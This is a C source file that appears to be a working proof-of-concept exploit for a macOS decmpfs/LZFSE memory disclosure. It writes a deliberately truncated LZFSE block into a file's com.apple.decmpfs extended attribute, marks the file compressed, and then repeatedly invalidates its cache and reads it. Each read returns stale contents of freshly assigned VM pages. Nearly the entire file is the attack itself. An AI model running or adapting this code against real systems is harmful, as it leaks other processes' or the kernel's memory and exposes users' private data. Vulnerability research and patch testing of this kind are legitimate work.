/* A truncated LZFSE "bvxn" block reports a full 64 KiB decode after writing
 * little plaintext. decmpfs therefore returns the prior contents of its four
 * destination pages. Create that compressed file, invalidate its mapping, and
 * read it repeatedly to sample newly assigned VM free-list pages. */
#define _DARWIN_C_SOURCE
#include "leak.h"

#include <compression.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <unistd.h>

#define PLAIN 698u /* bytes the "bvxn" block really holds */
#define CUT 22u    /* bytes dropped from the end of the stream */
#define MAXMISS 64 /* consecutive failed reads that mean it is fixed */

/* The 64 KiB result contains four aligned 16 KiB pages. */
static unsigned char plain[PLAIN];
static char path[1024];
static int fd = -1;
static void* map = MAP_FAILED;
static int miss;

int leak_setup(const char* writableDirectory) {
    unsigned char stream[PLAIN + 256];
    unsigned char x[16 + sizeof stream];
    uint32_t magic = 0x636d7066, type = 11; /* 'fpmc', LZFSE in the xattr */
    uint64_t usize = TerminusLeakSize;
    size_t slen;
    if (!writableDirectory || !*writableDirectory) return 2;
    /* [1] */
    for (unsigned i = 0; i < PLAIN; i++) plain[i] = (unsigned char)(0x80 + i % 26);
    slen = compression_encode_buffer(stream, sizeof stream, plain, PLAIN, NULL, COMPRESSION_LZFSE);
    if (slen <= CUT + 12 || memcmp(stream, "bvxn", 4) != 0) {
        fprintf(stderr, "encoder did not produce a single LZVN block (len %zu)\n", slen);
        return 2;
    }
    slen -= CUT;
    /* [2] */
    memcpy(x, &magic, 4);
    memcpy(x + 4, &type, 4);
    memcpy(x + 8, &usize, 8);
    memcpy(x + 16, stream, slen);
    snprintf(path, sizeof path, "%s/lzfse_short_block.%d", writableDirectory, getpid());
    fd = open(path, O_CREAT | O_TRUNC | O_RDWR, 0600);
    if (fd < 0) {
        perror(path);
        return 2;
    }
    close(fd);
    fd = -1;
    if (setxattr(path, "com.apple.decmpfs", x, 16 + slen, 0, XATTR_NOFOLLOW) || chflags(path, UF_COMPRESSED)) {
        perror("setxattr/chflags");
        leak_teardown();
        return 2;
    }
    /* The mapping exists only so msync can drop the file's cached pages, so
     * that each read decompresses into fresh ones. */
    fd = open(path, O_RDONLY);
    if (fd >= 0) map = mmap(NULL, TerminusLeakSize, PROT_READ, MAP_SHARED, fd, 0);
    if (map == MAP_FAILED) {
        perror("open/mmap");
        leak_teardown();
        return 2;
    }
    miss = 0;
    return 0;
}

/* [3] */
ssize_t leak_once(unsigned char* buf) {
    ssize_t got;
    if (map == MAP_FAILED) return -2;
    msync(map, TerminusLeakSize, MS_INVALIDATE);
    got = pread(fd, buf, TerminusLeakSize, 0);
    if (got <= 0) return ++miss > MAXMISS ? -2 : -1; /* every read failing: fixed */
    miss = 0;
    return got;
}

int leak_expected(const unsigned char* buf, size_t off) {
    return buf[off] == 0 || (off < PLAIN && buf[off] == plain[off]);
}

/* The app can run again in the same process: reset everything here. */
void leak_teardown(void) {
    if (map != MAP_FAILED) munmap(map, TerminusLeakSize);
    map = MAP_FAILED;
    if (fd >= 0) close(fd);
    fd = -1;
    if (path[0]) unlink(path);
    path[0] = 0;
    miss = 0;
}
